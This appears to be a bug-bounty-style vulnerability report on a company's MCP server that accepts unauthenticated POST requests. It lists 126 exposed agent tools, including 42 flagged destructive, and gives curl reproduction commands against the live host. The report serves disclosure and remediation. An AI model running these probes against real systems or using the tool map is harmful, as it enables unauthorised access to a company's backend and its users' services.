# Report 36: NWRA Dedicated MCP Server — Unauthenticated Tool Listing and Public Tool Invocation

**Target:** `mcp.northwestregisteredagent.com`
**Date:** 2026-12-09
**Severity:** Medium (CVSS 5.3)
**CWE:** CWE-306 (Missing Authentication for Critical Function)

---

## Summary

A dedicated Model Context Protocol (MCP) server for Northwest Registered Agent (`mcp.northwestregisteredagent.com`) returns `401 Unauthorized` on `GET /` but accepts unauthenticated `POST /` requests with a valid JSON-RPC body. This authentication bypass allows any unauthenticated caller to:

1. **Enumerate all 126 internal MCP tools** including 42 flagged as `destructiveHint: true`
2. **Invoke 3 `public_*` tools** that expose internal UUIDs, pricing data, and company name availability
3. **Discover internal API architecture** — OAuth2 scopes, Keycloak realm references, and tool capability surface

---

## Vulnerability Details

### Authentication Bypass: GET vs POST

```
GET https://mcp.northwestregisteredagent.com/
→ 401 {"detail":"Invalid credentials."}

POST https://mcp.northwestregisteredagent.com/
Content-Type: application/json
{"jsonrpc":"2.0","method":"tools/list","params":{},"id":1}
→ 200 OK — full tool list returned
```

The server enforces authentication on `GET` requests but not on `POST` requests with a JSON-RPC body. This is a method-level auth bypass.

### Tool Count and Classification

| Category | Count |
|---|---|
| Total tools | 126 |
| `v2_client__*` (authenticated) | 123 |
| `public_*` (explicitly public) | 3 |
| `readOnlyHint: true` | 66 |
| `destructiveHint: true` | 42 |

### Destructive Tools Enumerated Unauthenticated

The following 42 tools are tagged `destructiveHint: true` and their names, descriptions, and input schemas are exposed without authentication:

```
v2_client__activate_email_hosting_addon_tool
v2_client__activate_monitoring_service_tool
v2_client__activate_website_hosting_addon_tool
v2_client__add_domain_renewal_to_cart_tool
v2_client__add_formation_to_cart_tool
v2_client__add_ra_service_to_cart
v2_client__apply_filing_field_suggestions_tool
v2_client__apply_service_field_suggestions_tool
v2_client__attach_number_to_provisioned_service
v2_client__cancel_service_tool
v2_client__change_email_hosting_plan_tool
v2_client__change_phone_service_plan_tool
v2_client__checkout_cart_tool
v2_client__create_document_request_tool
v2_client__create_domain_dns_record_tool
v2_client__delete_company_signature_tool
v2_client__delete_domain_dns_record_tool
v2_client__delete_domain_forwarding_tool
v2_client__delete_email_forwarding_tool
v2_client__enable_autopay_tool
v2_client__get_vehicle_registration_options_tool
v2_client__pay_invoice_tool
v2_client__purchase_compliance_service_tool
v2_client__reactivate_email_hosting_tool
v2_client__reactivate_phone_service_tool
v2_client__register_included_domain_tool
v2_client__remove_from_cart_tool
v2_client__set_bulk_domain_forwarding_tool
v2_client__set_domain_auto_renew_tool
v2_client__set_domain_forwarding_tool
v2_client__set_domain_privacy_tool
v2_client__update_call_forwarding_tool
v2_client__update_cnam_tool
v2_client__update_company_details_tool
v2_client__update_company_name_tool
v2_client__update_domain_dns_record_tool
v2_client__update_domain_forwarding_tool
v2_client__update_domain_lock_tool
v2_client__update_domain_nameservers_tool
v2_client__update_email_forwarding_tool
v2_client__update_phone_settings_tool
v2_client__update_voicemail_settings_tool
```

### Public Tool Invocation — Internal UUIDs Exposed

The 3 `public_*` tools are callable without authentication. Confirmed working responses:

**`public_check_company_name_tool`** — Checks name availability against state records:
```json
POST / {"method":"tools/call","params":{"name":"public_check_company_name_tool","arguments":{"name":"Acme Holdings LLC","state":"DE"}}}
→ {"name":"Acme Holdings LLC","available":false,"can_continue":true,"check_failed":false,
   "summary":"Our search of state records indicates \"Acme Holdings LLC\" may be unavailable...","state":"Delaware"}
```

**`public_formation_bundles_tool`** — Returns internal product UUIDs:
```json
POST / {"method":"tools/call","params":{"name":"public_formation_bundles_tool","arguments":{"state":"DE"}}}
→ {"entity_type_id":"74c772c3-7381-41a4-a50a-0160da5f1e10",
   "filing_product_id":"8f63d6c6-76e6-4ed2-95a1-61e2729147c6",
   "jurisdiction_id":"..."}
```
This exposes internal UUIDs for entity types and filing products that could be used in subsequent authenticated API calls (IDOR attack surface).

**`public_account_creation_tool`** — Schema reveals account creation flow: requires `email`, `first_name`, `last_name`, `business_name`, `state`, `accepted_terms`.

### Security Scheme Disclosed

The tool list response includes the OAuth2 configuration required for authenticated tool calls:

```json
"_meta": {
  "securitySchemes": {
    "oauth2": {
      "type": "oauth2",
      "flows": {
        "authorizationCode": {
          "authorizationUrl": "https://id.northwestregisteredagent.com/auth/...",
          "tokenUrl": "https://id.northwestregisteredagent.com/auth/...",
          "scopes": {"openid": "...", "profile": "...", "email": "..."}
        }
      }
    }
  }
}
```

---

## Impact

1. **Full internal tool surface disclosure**: An attacker learns every available action the NWRA AI agent can perform on behalf of users — a detailed map of the backend API surface.

2. **Internal UUID enumeration**: `public_formation_bundles_tool` returns `entity_type_id`, `filing_product_id`, and `jurisdiction_id` UUIDs that may be useful in IDOR attacks against other NWRA API endpoints.

3. **Attack surface amplification**: The 42 destructive tool schemas expose input parameter names and types, reducing the effort required to craft authenticated attacks if an attacker obtains a user token through other means (phishing, credential stuffing).

4. **Competitive intelligence**: Pricing, filing fees, state availability, and product bundle structures are exposed without authentication.

---

## Reproduction

```bash
# 1. GET returns 401
curl -s https://mcp.northwestregisteredagent.com/ -X GET

# 2. POST bypasses auth — returns full tool list
curl -s https://mcp.northwestregisteredagent.com/ \
  -H "Content-Type: application/json" \
  -d '{"jsonrpc":"2.0","method":"tools/list","params":{},"id":1}'

# 3. Invoke public tool without auth
curl -s https://mcp.northwestregisteredagent.com/ \
  -H "Content-Type: application/json" \
  -d '{"jsonrpc":"2.0","method":"tools/call","params":{"name":"public_formation_bundles_tool","arguments":{"state":"DE"}},"id":2}'
```

---

## Remediation

1. **Apply authentication to all HTTP methods** — the `tools/list` JSON-RPC method should require the same OAuth2 bearer token as the `v2_client__*` tools require for invocation.

2. **Restrict `tools/list` to authenticated sessions only** — if the endpoint is meant to serve an AI assistant, the assistant should authenticate before receiving the tool manifest.

3. **If public access is intentional**, document and restrict the response to only the 3 `public_*` tools; do not return `v2_client__*` tool schemas to unauthenticated callers.

---

## CVSS Score

**CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N = 5.3 Medium**

- AV:N — Network accessible
- AC:L — No special conditions
- PR:N — No authentication required
- UI:N — No user interaction
- C:L — Partial confidentiality impact (internal architecture, UUIDs, pricing)
- I:N — No direct write impact (tool invocation still requires auth per `v2_client__*`)
- A:N — No availability impact

---

## Related Findings

- **Report 30**: `chat-agent.corporatetools.com` — CT MCP server unauthenticated tool disclosure (similar bypass)
- **Report 32**: `mcp.northwestregisteredagent.com` pre-discovery reference
- **Report 34**: KC realm scope infrastructure disclosure (overlapping infrastructure disclosure theme)
